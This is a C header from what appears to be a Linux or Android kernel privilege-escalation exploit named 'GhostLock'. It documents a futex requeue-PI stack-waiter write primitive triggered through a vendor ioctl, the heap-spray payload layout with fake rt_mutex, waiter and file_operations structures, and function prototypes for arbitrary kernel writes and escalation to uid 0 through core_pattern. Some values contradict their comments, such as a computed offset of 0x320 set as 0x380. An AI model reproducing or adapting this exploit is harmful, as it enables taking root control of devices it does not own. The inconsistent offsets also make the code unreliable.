/* glstage -- the GhostLock write primitive and the escalation that follows it.
 *
 * The primitive, in one paragraph.  A thread W blocks in
 * FUTEX_WAIT_REQUEUE_PI, so rt_mutex_start_proxy_lock() has put a
 * struct rt_mutex_waiter on W's kernel stack.  Requeueing that waiter while a
 * deadlock cycle exists makes the chain walk return -EDEADLK, and the rollback
 * clears the *requeuer's* pi_blocked_on instead of W's -- W keeps a stale
 * pointer to its own stack slot.  W then makes exactly one more syscall: an
 * ioctl on /dev/hwlog_exception whose 1288-byte copy_from_user lands on that
 * slot, so every field of the waiter is now attacker chosen.  Finally another
 * thread calls sched_setattr(W), which re-enters
 * rt_mutex_adjust_prio_chain(), dequeues the forged waiter and lets
 * rb_erase_cached() perform *(waiter->rb_left) = waiter->__rb_parent_color.
 *
 * All the offsets in here are measured from this build's vmlinux; see
 * notes/MILESTONE-RECLAIM-PROVEN.md and scripts/measure-carriers.py.
 */
#ifndef GL_STAGE_H
#define GL_STAGE_H

#include <stddef.h>
#include <stdint.h>

/* Offset inside the 1288-byte erecovery payload at which rt_waiter begins:
 *   SyS_ioctl(0x40) + do_vfs_ioctl(0x90) + erecovery_ioctl(0x10)
 *   + erecovery_write_event_user(0x540) - buffer@sp+0x30  ->  E-0x5f0
 *   rt_waiter = SyS_futex(0x80) + do_futex(0x120) + fwrp(0x1c0) - waiter@sp+0x90
 *             = E-0x2d0
 *   offset = 0x5f0 - 0x2d0 = 0x320
 */
#define GL_WAITER_OFF 0x380u
#define GL_CARRIER_LEN 0x508u

/* Layout inside the sprayed 8160-byte xattr value.  The value starts at
 * S + 0x20 because tmpfs allocates struct simple_xattr + size. */
/* Payload offset inside the reclaimed block.  setxattr stores a struct
 * simple_xattr header first (0x20), an AF_UNIX skb data area does not. */
#ifndef GL_HDR
#define GL_HDR 0x20u
#endif
#define GL_LOCK_OFF 0x040u /* -> S+0x060 */
#define GL_W_OFF 0x0C0u    /* -> S+0x0E0 */
#define GL_FOPS_OFF 0x200u /* -> S+0x220 */

/* Each *(target) = value needs its own (fake lock, fake top waiter) pair,
 * because the walk dequeues the waiter and clears its rb node.  Three writes
 * (read mm->owner, then cred and real_cred) therefore need three pairs. */
#define GL_PAIR_BASE 0x400u	/* payload offset of pair 0 */
#define GL_PAIR_STRIDE 0x100u	/* lock at +0x00, waiter at +0x80 */
#define GL_PAIR_COUNT 5

struct gl_page {
	uint64_t base; /* S + GL_HDR: address of payload[0] */
	uint64_t lock;
	uint64_t waiter;
	uint64_t fops;
	uint64_t task;
	uint64_t locks[GL_PAIR_COUNT];
	uint64_t waiters[GL_PAIR_COUNT];
};

/* Lay the fake rt_mutex, the fake top waiter and the fake file_operations into
 * the spray value.  `unlocked_ioctl` is set to `store_gadget`. */
void gl_build_page(uint8_t *payload, size_t len, uint64_t S,
		   uint64_t store_gadget, uint64_t fake_task,
		   struct gl_page *out);

/* Perform one *(target) = value.  Returns 0 on success (the walk ran), -1 if
 * the futex dance or the carrier did not get far enough. */
int gl_write(uint64_t fake_lock, uint64_t fake_task, uint64_t target,
	     uint64_t value, int hwlog_fd, int verbose);

/* Everything from "ashmem_misc.fops is now ours" to uid 0. */
int gl_escalate(uint64_t core_pattern, uint64_t store_gadget,
		const char *helper_path, int verbose);

/* The core-dump pipe handler: runs as uid 0, writes the proof file. */
int gl_helper_main(const char *proof);

/* Read /proc/kallsyms for one symbol.  Returns 0 if found. */
int gl_ksym(const char *name, uint64_t *out);

/* Create /dev/ashmem from /proc/misc (needs root; call before dropping). */
int gl_make_ashmem_node(char *path, size_t path_len);

#endif /* GL_STAGE_H */
